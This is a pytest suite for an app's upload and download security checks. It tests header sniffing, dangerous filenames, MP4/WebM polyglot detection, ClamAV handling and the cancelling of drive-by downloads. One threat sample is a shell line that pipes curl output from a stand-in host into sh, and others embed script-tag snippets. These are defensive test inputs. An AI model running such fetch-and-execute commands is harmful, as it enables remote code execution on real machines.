"""Unit and integration tests for multi-layer download/upload threat security."""
from __future__ import annotations

import io
import os
import struct
from pathlib import Path
from unittest.mock import AsyncMock, MagicMock

import pytest
from fastapi import HTTPException, UploadFile

from app.services import file_security
from app.services.file_security import (
    inspect_header_bytes,
    inspect_http_headers,
    is_dangerous_filename,
    preflight_requests_media_stream,
    scan_file_for_threats,
)


def _mp4_box(box_type: bytes, payload: bytes) -> bytes:
    assert len(box_type) == 4
    return struct.pack(">I4s", 8 + len(payload), box_type) + payload


def _valid_minimal_mp4() -> bytes:
    return (
        _mp4_box(b"ftyp", b"isom\x00\x00\x02\x00isomiso2")
        + _mp4_box(b"moov", _mp4_box(b"mvhd", b"\x00" * 32))
        + _mp4_box(b"mdat", b"\x00" * 128)
    )


def test_blocks_executables_scripts_archives_and_accepts_real_media_headers():
    threats = [
        b"MZ\x90\x00\x03\x00\x00\x00" + b"\x00" * 64,
        b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 64,
        b"\xcf\xfa\xed\xfe\x07\x00\x00\x01" + b"\x00" * 64,
        b"\xca\xfe\xba\xbe\x00\x00\x00\x02" + b"\x00" * 64,
        b"xar!\x00\x1c\x00\x01" + b"\x00" * 64,
        b"PK\x03\x04\x14\x00\x00\x00" + b"\x00" * 64,
        b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64,
        b"#!/bin/bash\ncurl http://bad.example | sh\n",
        b"  <!DOCTYPE html><html><script>alert(1)</script></html>",
        b"%PDF-1.7\n...",
        b"completely unknown binary payload 123456",
    ]
    for sample in threats:
        res = inspect_header_bytes(sample, allow_media_only=True)
        assert res.safe is False, f"Expected threat block for {sample[:16]!r}"

    mp4 = inspect_header_bytes(b"\x00\x00\x00\x18ftypisom\x00\x00\x02\x00", allow_media_only=True)
    assert mp4.safe is True and mp4.detected_type == "mp4"

    webm = inspect_header_bytes(b"\x1a\x45\xdf\xa3\x9f\x42\x86\x81\x01", allow_media_only=True)
    assert webm.safe is True and webm.detected_type == "webm_mkv"


def test_dangerous_filename_and_http_header_validation():
    assert is_dangerous_filename("setup.exe") is not None
    assert is_dangerous_filename("movie.mp4.lnk") is not None
    assert is_dangerous_filename("installer.pkg?dl=1") is not None
    assert is_dangerous_filename("clean_video.mp4") is None

    bad_ct = inspect_http_headers("https://cdn.example/v.mp4", content_type="text/html; charset=utf-8")
    assert bad_ct.safe is False

    bad_cd = inspect_http_headers(
        "https://cdn.example/stream",
        content_type="application/octet-stream",
        content_disposition='attachment; filename="patch.dmg"',
    )
    assert bad_cd.safe is False

    ok = inspect_http_headers("https://cdn.example/video.mp4", content_type="video/mp4")
    assert ok.safe is True


def test_mp4_polyglot_trailing_bytes_and_hidden_atom_payloads_rejected(tmp_path):
    clean_mp4 = tmp_path / "clean.mp4"
    clean_mp4.write_bytes(_valid_minimal_mp4())
    clean_res = scan_file_for_threats(clean_mp4, expected_kind="media", run_av=False)
    assert clean_res.safe is True
    assert clean_res.detected_type == "mp4"
    assert clean_res.sha256

    # Trailing polyglot binary appended after last MP4 atom
    trailing = tmp_path / "trailing.mp4"
    trailing.write_bytes(_valid_minimal_mp4() + b"PK\x03\x04HIDDEN_ARCHIVE")
    trail_res = scan_file_for_threats(trailing, expected_kind="media", run_av=False)
    assert trail_res.safe is False
    assert "MP4" in trail_res.reason

    # Embedded executable/script inside a padding atom
    evil_atom = tmp_path / "hidden_atom.mp4"
    evil_data = (
        _mp4_box(b"ftyp", b"isom\x00\x00\x02\x00isom")
        + _mp4_box(b"free", b"\x00\x00<script>steal()</script>\x00")
        + _mp4_box(b"moov", _mp4_box(b"mvhd", b"\x00" * 32))
    )
    evil_atom.write_bytes(evil_data)
    atom_res = scan_file_for_threats(evil_atom, expected_kind="media", run_av=False)
    assert atom_res.safe is False
    assert "script" in atom_res.reason.lower()

    # Non-MP4 WebM with appended ZIP polyglot trailer
    webm_bad = tmp_path / "poly.webm"
    webm_bad.write_bytes(b"\x1a\x45\xdf\xa3" + b"\x00" * 5000 + b"PK\x03\x04TROJAN")
    webm_res = scan_file_for_threats(webm_bad, expected_kind="media", run_av=False)
    assert webm_res.safe is False
    assert "trailer" in webm_res.reason.lower() or "polyglot" in webm_res.reason.lower()


def test_clamav_mode_auto_detect_and_required_fail_closed(tmp_path, monkeypatch):
    clean_mp4 = tmp_path / "sample.mp4"
    clean_mp4.write_bytes(_valid_minimal_mp4())

    monkeypatch.setattr(file_security._settings_mock if hasattr(file_security, "_settings_mock") else file_security, "shutil", file_security.shutil, raising=False)

    # Required mode without ClamAV installed fails closed
    fake_settings = MagicMock(malware_scan_enabled=True, clamav_mode="required")
    monkeypatch.setattr(file_security, "get_settings", lambda: fake_settings)
    monkeypatch.setattr(file_security.shutil, "which", lambda _name: None)
    res_req = scan_file_for_threats(clean_mp4, run_av=True)
    assert res_req.safe is False and res_req.engine == "clamav"

    # Simulated ClamAV virus match
    fake_settings.clamav_mode = "auto"
    monkeypatch.setattr(file_security.shutil, "which", lambda name: "/usr/bin/clamscan" if name == "clamscan" else None)
    monkeypatch.setattr(
        file_security.subprocess,
        "run",
        lambda *a, **kw: MagicMock(returncode=1, stdout="sample.mp4: Eicar-Test-Signature FOUND", stderr=""),
    )
    res_av = scan_file_for_threats(clean_mp4, run_av=True)
    assert res_av.safe is False
    assert "Eicar-Test-Signature" in res_av.reason


@pytest.mark.asyncio
async def test_download_http_direct_aborts_on_disguised_executable(tmp_path, monkeypatch):
    from app.services.scraper import media

    monkeypatch.setattr(media._settings, "temp_storage_dir", str(tmp_path))
    out_path = str(tmp_path / "payload.mp4")

    class FakeResp:
        status_code = 200
        url = "https://cdn.example/video.mp4"
        headers = {"content-type": "video/mp4", "content-length": "4096"}

        async def __aenter__(self):
            return self

        async def __aexit__(self, *args):
            return False

        async def aiter_bytes(self, _n):
            # Attacker disguises a Windows PE binary as Content-Type: video/mp4
            yield b"MZ\x90\x00\x03\x00\x00\x00" + b"\x00" * 1024

    class FakeClient:
        def __init__(self, *a, **kw):
            pass

        async def __aenter__(self):
            return self

        async def __aexit__(self, *args):
            return False

        def stream(self, *a, **kw):
            return FakeResp()

    monkeypatch.setattr(media.httpx, "AsyncClient", FakeClient)
    res = await media._download_http_direct("https://cdn.example/video.mp4", "https://site.example/", "UA", out_path)
    assert res is None
    assert not os.path.exists(out_path)
    assert not os.path.exists(out_path + ".part")


def test_save_upload_file_and_proxy_preflight_reject_malware(tmp_path, monkeypatch):
    from app.routers import upload_utils

    settings = MagicMock(temp_storage_dir=str(tmp_path), malware_scan_enabled=True, clamav_mode="off")
    monkeypatch.setattr(upload_utils, "get_settings", lambda: settings)

    bad_ext = UploadFile(filename="player_update.dmg", file=io.BytesIO(b"xar!"))
    with pytest.raises(HTTPException) as exc:
        upload_utils.save_upload_file(bad_ext)
    assert exc.value.status_code == 400

    disguised = UploadFile(filename="clip.mp4", file=io.BytesIO(b"MZ\x90\x00" + b"\x00" * 512))
    with pytest.raises(HTTPException) as exc2:
        upload_utils.save_upload_file(disguised)
    assert exc2.value.status_code == 400
    assert list(tmp_path.iterdir()) == []

    # Proxy preflight rejects HTML masquerading behind valid path
    fake_resp = MagicMock()
    fake_resp.url = "https://cdn.example/clip.mp4"
    fake_resp.headers = {"content-type": "application/octet-stream"}
    fake_resp.iter_content = lambda chunk_size=65536: iter([b"<html>phishing page</html>"])
    with pytest.raises(ValueError):
        preflight_requests_media_stream(fake_resp)


@pytest.mark.asyncio
async def test_open_context_disables_browser_downloads_and_cancels_drive_bys():
    from app.services.scraper.pipeline import _guard_page_downloads, _open_context

    listeners: dict[str, list] = {}

    class FakeContext:
        def on(self, ev, fn):
            listeners.setdefault(ev, []).append(fn)

    class FakeBrowser:
        native_fingerprint = True

        def __init__(self):
            self.kwargs = None

        async def new_context(self, **kwargs):
            self.kwargs = kwargs
            return FakeContext()

    browser = FakeBrowser()
    await _open_context(browser, user_agent="UA")
    assert browser.kwargs["accept_downloads"] is False
    assert "page" in listeners

    dl_handlers: dict[str, list] = {}

    class FakePage:
        def on(self, ev, fn):
            dl_handlers.setdefault(ev, []).append(fn)

    fake_dl = MagicMock()
    fake_dl.suggested_filename = "virus.exe"
    fake_dl.url = "https://ads.example/virus.exe"
    fake_dl.cancel = AsyncMock()
    fake_dl.delete = AsyncMock()

    _guard_page_downloads(FakePage())
    dl_handlers["download"][0](fake_dl)
    import asyncio
    await asyncio.sleep(0)
    fake_dl.cancel.assert_awaited_once()
